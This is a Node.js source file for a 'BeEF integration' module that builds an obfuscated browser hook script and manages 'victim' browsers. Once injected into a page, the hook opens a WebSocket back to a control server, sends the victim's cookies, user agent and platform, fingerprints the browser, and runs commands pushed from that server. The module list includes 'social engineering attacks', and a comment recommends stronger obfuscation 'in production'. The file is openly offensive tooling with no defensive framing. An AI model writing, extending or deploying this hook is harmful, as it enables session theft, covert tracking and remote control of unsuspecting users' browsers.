/**
 * BeEF Integration Module
 * Handles integration with the Browser Exploitation Framework
 */

const WebSocket = require('ws');
const crypto = require('crypto');
const path = require('path');
const fs = require('fs');

class BeEFIntegration {
    constructor(options = {}) {
        this.options = {
            beefUrl: process.env.BEEF_URL || 'http://localhost:3333',
            beefHookPath: '/hook.js',
            beefKey: process.env.BEEF_KEY || 'beef_key',
            dataDir: path.join(__dirname, '..', 'data'),
            ...options
        };

        this.hooks = new Map();
        this.modules = new Map();
        this.commands = new Map();
        
        this.loadModules();
        this.setupDataDirectory();
    }

    setupDataDirectory() {
        const dirs = [
            path.join(this.options.dataDir, 'beef/hooks'),
            path.join(this.options.dataDir, 'beef/logs'),
            path.join(this.options.dataDir, 'beef/results')
        ];

        dirs.forEach(dir => {
            if (!fs.existsSync(dir)) {
                fs.mkdirSync(dir, { recursive: true });
            }
        });
    }

    loadModules() {
        // Core BeEF modules
        this.modules.set('get_system_info', {
            name: 'Get System Information',
            description: 'Retrieves detailed system information from the victim browser',
            category: 'Information Gathering',
            execute: this.executeSystemInfo.bind(this)
        });

        this.modules.set('get_browser_plugins', {
            name: 'Get Browser Plugins',
            description: 'Lists all browser plugins installed in the victim browser',
            category: 'Information Gathering',
            execute: this.executeBrowserPlugins.bind(this)
        });

        this.modules.set('fingerprint_browser', {
            name: 'Browser Fingerprinting',
            description: 'Creates a detailed fingerprint of the victim browser',
            category: 'Information Gathering',
            execute: this.executeFingerprinting.bind(this)
        });

        this.modules.set('social_engineering', {
            name: 'Social Engineering',
            description: 'Executes social engineering attacks',
            category: 'Social Engineering',
            execute: this.executeSocialEngineering.bind(this)
        });

        // Add more modules as needed
    }

    generateHookCode(victimId) {
        const hookScript = `
            (function() {
                var beef = {
                    id: "${victimId}",
                    url: "${this.options.beefUrl}",
                    commands: {},
                    modules: {}
                };

                // Core functionality
                beef.init = function() {
                    this.connect();
                    this.setupModules();
                    this.startHeartbeat();
                };

                beef.connect = function() {
                    this.ws = new WebSocket(this.url.replace('http', 'ws') + '/hook');
                    this.ws.onmessage = this.handleMessage.bind(this);
                    this.ws.onopen = this.handleConnect.bind(this);
                    this.ws.onclose = this.handleDisconnect.bind(this);
                };

                beef.handleMessage = function(event) {
                    var data = JSON.parse(event.data);
                    if (data.command && this.commands[data.command]) {
                        this.commands[data.command](data.params);
                    }
                };

                beef.handleConnect = function() {
                    this.sendData('init', {
                        id: this.id,
                        userAgent: navigator.userAgent,
                        platform: navigator.platform,
                        cookies: document.cookie
                    });
                };

                beef.setupModules = function() {
                    // System Information
                    this.modules.systemInfo = {
                        getBrowserInfo: function() {
                            return {
                                userAgent: navigator.userAgent,
                                platform: navigator.platform,
                                language: navigator.language,
                                cookiesEnabled: navigator.cookieEnabled,
                                doNotTrack: navigator.doNotTrack,
                                plugins: Array.from(navigator.plugins).map(p => p.name)
                            };
                        },
                        getScreenInfo: function() {
                            return {
                                width: screen.width,
                                height: screen.height,
                                colorDepth: screen.colorDepth,
                                pixelDepth: screen.pixelDepth
                            };
                        }
                    };

                    // Network Information
                    this.modules.network = {
                        getConnectionInfo: function() {
                            const connection = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
                            return connection ? {
                                type: connection.type,
                                effectiveType: connection.effectiveType,
                                downlinkMax: connection.downlinkMax,
                                rtt: connection.rtt
                            } : {};
                        }
                    };

                    // Fingerprinting
                    this.modules.fingerprint = {
                        generate: function() {
                            return {
                                canvas: this.getCanvasFingerprint(),
                                webgl: this.getWebGLFingerprint(),
                                fonts: this.getFonts(),
                                audio: this.getAudioFingerprint()
                            };
                        },
                        getCanvasFingerprint: function() {
                            const canvas = document.createElement('canvas');
                            const ctx = canvas.getContext('2d');
                            // Add canvas fingerprinting code
                            return canvas.toDataURL();
                        }
                    };
                };

                beef.startHeartbeat = function() {
                    setInterval(() => {
                        this.sendData('heartbeat', { timestamp: Date.now() });
                    }, 30000);
                };

                beef.sendData = function(type, data) {
                    if (this.ws && this.ws.readyState === WebSocket.OPEN) {
                        this.ws.send(JSON.stringify({
                            type: type,
                            victimId: this.id,
                            data: data,
                            timestamp: Date.now()
                        }));
                    }
                };

                // Initialize
                beef.init();
            })();
        `;

        return this.obfuscateCode(hookScript);
    }

    obfuscateCode(code) {
        // Basic obfuscation - in production, use a proper JavaScript obfuscator
        return code.replace(/\s+/g, ' ').trim();
    }

    async registerHook(victimId, hookData) {
        const hook = {
            id: victimId,
            data: hookData,
            registeredAt: new Date().toISOString(),
            lastSeen: new Date().toISOString(),
            status: 'active',
            commands: []
        };

        this.hooks.set(victimId, hook);
        await this.saveHookData(hook);

        return hook;
    }

    async executeCommand(victimId, command, params = {}) {
        const hook = this.hooks.get(victimId);
        if (!hook) {
            throw new Error('Hook not found');
        }

        const commandId = crypto.randomBytes(16).toString('hex');
        const commandData = {
            id: commandId,
            command,
            params,
            timestamp: new Date().toISOString(),
            status: 'pending'
        };

        hook.commands.push(commandData);
        this.commands.set(commandId, commandData);

        await this.saveCommandData(victimId, commandData);

        return commandId;
    }

    async handleCommandResult(victimId, commandId, result) {
        const hook = this.hooks.get(victimId);
        const command = this.commands.get(commandId);

        if (hook && command) {
            command.status = 'completed';
            command.result = result;
            command.completedAt = new Date().toISOString();

            await this.saveCommandResult(victimId, commandId, result);
        }
    }

    // Module execution methods
    async executeSystemInfo(victimId) {
        return this.executeCommand(victimId, 'get_system_info');
    }

    async executeBrowserPlugins(victimId) {
        return this.executeCommand(victimId, 'get_browser_plugins');
    }

    async executeFingerprinting(victimId) {
        return this.executeCommand(victimId, 'fingerprint_browser');
    }

    async executeSocialEngineering(victimId, params) {
        return this.executeCommand(victimId, 'social_engineering', params);
    }

    // Data persistence methods
    async saveHookData(hook) {
        const filename = path.join(this.options.dataDir, 'beef/hooks', `${hook.id}.json`);
        await fs.promises.writeFile(filename, JSON.stringify(hook, null, 2));
    }

    async saveCommandData(victimId, command) {
        const filename = path.join(this.options.dataDir, 'beef/logs', `${victimId}_${command.id}.json`);
        await fs.promises.writeFile(filename, JSON.stringify(command, null, 2));
    }

    async saveCommandResult(victimId, commandId, result) {
        const filename = path.join(this.options.dataDir, 'beef/results', `${victimId}_${commandId}.json`);
        await fs.promises.writeFile(filename, JSON.stringify(result, null, 2));
    }

    // Utility methods
    getModules() {
        return Array.from(this.modules.entries()).map(([id, module]) => ({
            id,
            name: module.name,
            description: module.description,
            category: module.category
        }));
    }

    getActiveHooks() {
        return Array.from(this.hooks.entries()).map(([id, hook]) => ({
            id,
            registeredAt: hook.registeredAt,
            lastSeen: hook.lastSeen,
            status: hook.status
        }));
    }

    async cleanup() {
        // Cleanup old data
        const maxAge = 7 * 24 * 60 * 60 * 1000; // 7 days
        const now = Date.now();

        // Cleanup hooks
        this.hooks.forEach((hook, id) => {
            const age = now - new Date(hook.lastSeen).getTime();
            if (age > maxAge) {
                this.hooks.delete(id);
            }
        });

        // Cleanup commands
        this.commands.forEach((command, id) => {
            const age = now - new Date(command.timestamp).getTime();
            if (age > maxAge) {
                this.commands.delete(id);
            }
        });
    }
}

module.exports = BeEFIntegration;